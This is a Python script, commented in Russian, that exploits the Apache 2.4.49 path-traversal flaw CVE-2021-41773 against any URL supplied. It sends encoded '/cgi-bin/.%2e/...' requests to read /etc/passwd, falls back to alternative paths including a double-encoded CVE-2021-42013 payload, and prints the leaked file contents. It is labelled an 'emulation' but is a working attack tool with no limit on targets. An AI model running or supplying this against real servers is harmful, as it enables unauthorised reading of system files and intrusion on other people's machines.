import requests
import sys

def check_vulnerability(target_url):
    """
    Эмулирует попытку эксплуатации CVE-2021-41773 для чтения /etc/passwd.
    """

    # Формируем путь для обхода директорий с URL-кодированием символов
    # Используем "%2e" для точки и "%2f" для слеша, чтобы обойти нормализацию
    traversal_path = "/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
    
    # Альтернативные варианты, если первый не сработает
    alternative_paths = [
        "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
        "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd"  # Двойное кодирование для CVE-2021-42013
    ]

    full_url = target_url.rstrip('/') + traversal_path
    print(f"[*] Целевой URL: {full_url}")

    try:
        # Выполняем GET-запрос к уязвимому пути
        response = requests.get(full_url, timeout=10, allow_redirects=False)
        
        # Анализируем ответ
        if response.status_code == 200:
            print("[!] ПОТЕНЦИАЛЬНАЯ УЯЗВИМОСТЬ ОБНАРУЖЕНА!")
            print("[+] Сервер вернул код 200 OK")
            print("[+] Первые 200 символов ответа:")
            print("-" * 50)
            print(response.text[:200])
            print("-" * 50)
            
            # Проверяем, содержит ли ответ признаки файла /etc/passwd
            if "root:" in response.text and "nobody:" in response.text:
                print("[+] Ответ содержит типичное содержимое /etc/passwd")
            else:
                print("[*] Ответ не похож на /etc/passwd, но сервер доступен по нестандартному пути")
        
        elif response.status_code == 403:
            print("[-] Сервер вернул 403 Forbidden. Возможно, уязвимость есть, но доступ к файлам запрещён конфигурацией 'require all denied'")
        else:
            print(f"[-] Уязвимость не подтверждена. Код ответа: {response.status_code}")
            
            # Пробуем альтернативные пути, если первый не сработал
            print("[*] Пробуем альтернативные пути...")
            for alt_path in alternative_paths:
                alt_url = target_url.rstrip('/') + alt_path
                alt_response = requests.get(alt_url, timeout=10, allow_redirects=False)
                if alt_response.status_code == 200:
                    print(f"[!] Альтернативный путь {alt_path} дал положительный результат!")
                    break
            else:
                print("[-] Альтернативные пути тоже не сработали.")
                
    except requests.exceptions.Timeout:
        print("[-] Ошибка: Таймаут соединения")
    except requests.exceptions.ConnectionError:
        print("[-] Ошибка: Не удалось подключиться к серверу")
    except Exception as e:
        print(f"[-] Произошла ошибка: {e}")

def main():
    if len(sys.argv) > 1:
        target = sys.argv[1]
    else:
        target = input("Введите целевой URL (например, http://example.com): ")
    
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    
    print("[+] Эмуляция атаки CVE-2021-41773 (Path Traversal в Apache 2.4.49)")
    print(f"[+] Цель: {target}")
    
    check_vulnerability(target)

if __name__ == "__main__":
    main()
